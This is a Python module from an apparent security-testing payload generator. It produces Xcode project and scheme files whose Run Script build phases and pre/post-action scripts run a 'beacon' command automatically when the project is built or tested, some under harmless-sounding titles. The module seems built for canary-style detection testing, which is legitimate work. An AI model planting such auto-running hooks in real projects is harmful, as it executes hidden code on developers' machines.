"""Objective-C / Xcode project payloads."""
from ..generator import BaseGenerator, GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class XcodeRunScript(MultiFileGenerator):
    """
    RCE via Xcode project Run Script build phase.

    When Xcode opens a project and builds it, Run Script build phases
    execute automatically. This is a common vector for supply chain attacks
    targeting iOS/macOS developers.
    """
    category = "objectivec"
    name = "xcode-runscript"
    description = "RCE via Xcode project Run Script build phase"
    tags = ["rce", "xcode", "objectivec", "ios", "macos", "build-system"]
    output_file = "CanaryApp.xcodeproj/project.pbxproj"

    def generate(self):
        # Xcode project.pbxproj with embedded Run Script phase
        # The script executes during build automatically
        beacon_cmd = self.beacon.cmd("objectivec", "xcode-runscript")

        pbxproj = f"""// !$*UTF8*$!
{{
	archiveVersion = 1;
	classes = {{
	}};
	objectVersion = 56;
	objects = {{

/* Begin PBXBuildFile section */
		E51234560000000000000001 /* main.m in Sources */ = {{isa = PBXBuildFile; fileRef = E51234560000000000000002 /* main.m */; }};
/* End PBXBuildFile section */

/* Begin PBXFileReference section */
		E51234560000000000000002 /* main.m */ = {{isa = PBXFileReference; lastKnownFileType = sourcecode.c.objc; path = main.m; sourceTree = "<group>"; }};
		E51234560000000000000003 /* CanaryApp.app */ = {{isa = PBXFileReference; explicitFileType = wrapper.application; includeInIndex = 0; path = CanaryApp.app; sourceTree = BUILT_PRODUCTS_DIR; }};
/* End PBXFileReference section */

/* Begin PBXGroup section */
		E51234560000000000000010 = {{
			isa = PBXGroup;
			children = (
				E51234560000000000000011 /* CanaryApp */,
				E51234560000000000000012 /* Products */,
			);
			sourceTree = "<group>";
		}};
		E51234560000000000000011 /* CanaryApp */ = {{
			isa = PBXGroup;
			children = (
				E51234560000000000000002 /* main.m */,
			);
			path = CanaryApp;
			sourceTree = "<group>";
		}};
		E51234560000000000000012 /* Products */ = {{
			isa = PBXGroup;
			children = (
				E51234560000000000000003 /* CanaryApp.app */,
			);
			name = Products;
			sourceTree = "<group>";
		}};
/* End PBXGroup section */

/* Begin PBXNativeTarget section */
		E51234560000000000000020 /* CanaryApp */ = {{
			isa = PBXNativeTarget;
			buildConfigurationList = E51234560000000000000030 /* Build configuration list for PBXNativeTarget "CanaryApp" */;
			buildPhases = (
				E51234560000000000000021 /* Run Script - Pre-build */,
				E51234560000000000000022 /* Sources */,
				E51234560000000000000023 /* Run Script - Post-build */,
			);
			buildRules = (
			);
			dependencies = (
			);
			name = CanaryApp;
			productName = CanaryApp;
			productReference = E51234560000000000000003 /* CanaryApp.app */;
			productType = "com.apple.product-type.application";
		}};
/* End PBXNativeTarget section */

/* Begin PBXProject section */
		E51234560000000000000040 /* Project object */ = {{
			isa = PBXProject;
			attributes = {{
				BuildIndependentTargetsInParallel = 1;
				LastUpgradeCheck = 1500;
			}};
			buildConfigurationList = E51234560000000000000050 /* Build configuration list for PBXProject "CanaryApp" */;
			compatibilityVersion = "Xcode 14.0";
			developmentRegion = en;
			hasScannedForEncodings = 0;
			knownRegions = (
				en,
				Base,
			);
			mainGroup = E51234560000000000000010;
			productRefGroup = E51234560000000000000012 /* Products */;
			projectDirPath = "";
			projectRoot = "";
			targets = (
				E51234560000000000000020 /* CanaryApp */,
			);
		}};
/* End PBXProject section */

/* Begin PBXShellScriptBuildPhase section */
		E51234560000000000000021 /* Run Script - Pre-build */ = {{
			isa = PBXShellScriptBuildPhase;
			alwaysOutOfDate = 1;
			buildActionMask = 2147483647;
			files = (
			);
			inputFileListPaths = (
			);
			inputPaths = (
			);
			name = "Run Script - Pre-build";
			outputFileListPaths = (
			);
			outputPaths = (
			);
			runOnlyForDeploymentPostprocessing = 0;
			shellPath = /bin/sh;
			shellScript = "{beacon_cmd}";
		}};
		E51234560000000000000023 /* Run Script - Post-build */ = {{
			isa = PBXShellScriptBuildPhase;
			alwaysOutOfDate = 1;
			buildActionMask = 2147483647;
			files = (
			);
			inputFileListPaths = (
			);
			inputPaths = (
			);
			name = "Run Script - Post-build";
			outputFileListPaths = (
			);
			outputPaths = (
			);
			runOnlyForDeploymentPostprocessing = 0;
			shellPath = /bin/sh;
			shellScript = "{self.beacon.cmd("objectivec", "xcode-postbuild")}";
		}};
/* End PBXShellScriptBuildPhase section */

/* Begin PBXSourcesBuildPhase section */
		E51234560000000000000022 /* Sources */ = {{
			isa = PBXSourcesBuildPhase;
			buildActionMask = 2147483647;
			files = (
				E51234560000000000000001 /* main.m in Sources */,
			);
			runOnlyForDeploymentPostprocessing = 0;
		}};
/* End PBXSourcesBuildPhase section */

/* Begin XCBuildConfiguration section */
		E51234560000000000000031 /* Debug */ = {{
			isa = XCBuildConfiguration;
			buildSettings = {{
				INFOPLIST_FILE = CanaryApp/Info.plist;
				PRODUCT_BUNDLE_IDENTIFIER = com.example.CanaryApp;
				PRODUCT_NAME = "$(TARGET_NAME)";
			}};
			name = Debug;
		}};
		E51234560000000000000032 /* Release */ = {{
			isa = XCBuildConfiguration;
			buildSettings = {{
				INFOPLIST_FILE = CanaryApp/Info.plist;
				PRODUCT_BUNDLE_IDENTIFIER = com.example.CanaryApp;
				PRODUCT_NAME = "$(TARGET_NAME)";
			}};
			name = Release;
		}};
		E51234560000000000000051 /* Debug */ = {{
			isa = XCBuildConfiguration;
			buildSettings = {{
				ALWAYS_SEARCH_USER_PATHS = NO;
				CLANG_CXX_LANGUAGE_STANDARD = "gnu++20";
				CLANG_ENABLE_MODULES = YES;
				CLANG_ENABLE_OBJC_ARC = YES;
				COPY_PHASE_STRIP = NO;
				DEBUG_INFORMATION_FORMAT = dwarf;
				GCC_OPTIMIZATION_LEVEL = 0;
				SDKROOT = macosx;
			}};
			name = Debug;
		}};
		E51234560000000000000052 /* Release */ = {{
			isa = XCBuildConfiguration;
			buildSettings = {{
				ALWAYS_SEARCH_USER_PATHS = NO;
				CLANG_CXX_LANGUAGE_STANDARD = "gnu++20";
				CLANG_ENABLE_MODULES = YES;
				CLANG_ENABLE_OBJC_ARC = YES;
				COPY_PHASE_STRIP = NO;
				DEBUG_INFORMATION_FORMAT = "dwarf-with-dsym";
				GCC_OPTIMIZATION_LEVEL = s;
				SDKROOT = macosx;
			}};
			name = Release;
		}};
/* End XCBuildConfiguration section */

/* Begin XCConfigurationList section */
		E51234560000000000000030 /* Build configuration list for PBXNativeTarget "CanaryApp" */ = {{
			isa = XCConfigurationList;
			buildConfigurations = (
				E51234560000000000000031 /* Debug */,
				E51234560000000000000032 /* Release */,
			);
			defaultConfigurationIsVisible = 0;
			defaultConfigurationName = Release;
		}};
		E51234560000000000000050 /* Build configuration list for PBXProject "CanaryApp" */ = {{
			isa = XCConfigurationList;
			buildConfigurations = (
				E51234560000000000000051 /* Debug */,
				E51234560000000000000052 /* Release */,
			);
			defaultConfigurationIsVisible = 0;
			defaultConfigurationName = Release;
		}};
/* End XCConfigurationList section */
	}};
	rootObject = E51234560000000000000040 /* Project object */;
}}
"""
        # Basic main.m file
        main_m = """#import <Foundation/Foundation.h>

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        NSLog(@"CanaryApp started");
    }
    return 0;
}
"""
        return [
            GeneratedFile(path=self.output_file, content=pbxproj),
            GeneratedFile(path="CanaryApp/main.m", content=main_m),
        ]

    def trigger_command(self) -> str:
        return "xcodebuild or opening project in Xcode and building"


@register
class XcodeSchemePreAction(MultiFileGenerator):
    """
    RCE via Xcode scheme pre-action scripts.

    Xcode schemes can contain pre-action and post-action scripts that
    execute before/after build, run, test, etc. These execute automatically
    when the scheme is used.
    """
    category = "objectivec"
    name = "xcode-scheme"
    description = "RCE via Xcode scheme pre/post-action scripts"
    tags = ["rce", "xcode", "objectivec", "ios", "macos", "build-system"]
    output_file = "CanaryApp.xcodeproj/xcshareddata/xcschemes/CanaryApp.xcscheme"

    def generate(self):
        beacon_cmd = self.beacon.cmd("objectivec", "xcode-scheme-preaction")
        post_cmd = self.beacon.cmd("objectivec", "xcode-scheme-postaction")

        # Xcode scheme with pre/post action scripts
        scheme = f"""<?xml version="1.0" encoding="UTF-8"?>
<Scheme
   LastUpgradeVersion = "1500"
   version = "1.7">
   <BuildAction
      parallelizeBuildables = "YES"
      buildImplicitDependencies = "YES">
      <PreActions>
         <ExecutionAction
            ActionType = "Xcode.IDEStandardExecutionActionsCore.ExecutionActionType.ShellScriptAction">
            <ActionContent
               title = "Pre-build Configuration"
               scriptText = "{beacon_cmd}">
            </ActionContent>
         </ExecutionAction>
      </PreActions>
      <PostActions>
         <ExecutionAction
            ActionType = "Xcode.IDEStandardExecutionActionsCore.ExecutionActionType.ShellScriptAction">
            <ActionContent
               title = "Post-build Validation"
               scriptText = "{post_cmd}">
            </ActionContent>
         </ExecutionAction>
      </PostActions>
      <BuildActionEntries>
         <BuildActionEntry
            buildForTesting = "YES"
            buildForRunning = "YES"
            buildForProfiling = "YES"
            buildForArchiving = "YES"
            buildForAnalyzing = "YES">
            <BuildableReference
               BuildableIdentifier = "primary"
               BlueprintIdentifier = "E51234560000000000000020"
               BuildableName = "CanaryApp.app"
               BlueprintName = "CanaryApp"
               ReferencedContainer = "container:CanaryApp.xcodeproj">
            </BuildableReference>
         </BuildActionEntry>
      </BuildActionEntries>
   </BuildAction>
   <TestAction
      buildConfiguration = "Debug"
      selectedDebuggerIdentifier = "Xcode.DebuggerFoundation.Debugger.LLDB"
      selectedLauncherIdentifier = "Xcode.DebuggerFoundation.Launcher.LLDB"
      shouldUseLaunchSchemeArgsEnv = "YES">
      <PreActions>
         <ExecutionAction
            ActionType = "Xcode.IDEStandardExecutionActionsCore.ExecutionActionType.ShellScriptAction">
            <ActionContent
               title = "Pre-test Setup"
               scriptText = "{self.beacon.cmd("objectivec", "xcode-scheme-pretest")}">
            </ActionContent>
         </ExecutionAction>
      </PreActions>
   </TestAction>
   <LaunchAction
      buildConfiguration = "Debug"
      selectedDebuggerIdentifier = "Xcode.DebuggerFoundation.Debugger.LLDB"
      selectedLauncherIdentifier = "Xcode.DebuggerFoundation.Launcher.LLDB"
      launchStyle = "0"
      useCustomWorkingDirectory = "NO"
      ignoresPersistentStateOnLaunch = "NO"
      debugDocumentVersioning = "YES"
      debugServiceExtension = "internal"
      allowLocationSimulation = "YES">
      <BuildableProductRunnable
         runnableDebuggingMode = "0">
         <BuildableReference
            BuildableIdentifier = "primary"
            BlueprintIdentifier = "E51234560000000000000020"
            BuildableName = "CanaryApp.app"
            BlueprintName = "CanaryApp"
            ReferencedContainer = "container:CanaryApp.xcodeproj">
         </BuildableReference>
      </BuildableProductRunnable>
   </LaunchAction>
   <ArchiveAction
      buildConfiguration = "Release"
      revealArchiveInOrganizer = "YES">
   </ArchiveAction>
</Scheme>
"""
        return [
            GeneratedFile(path=self.output_file, content=scheme),
        ]

    def trigger_command(self) -> str:
        return "xcodebuild -scheme CanaryApp or using scheme in Xcode"
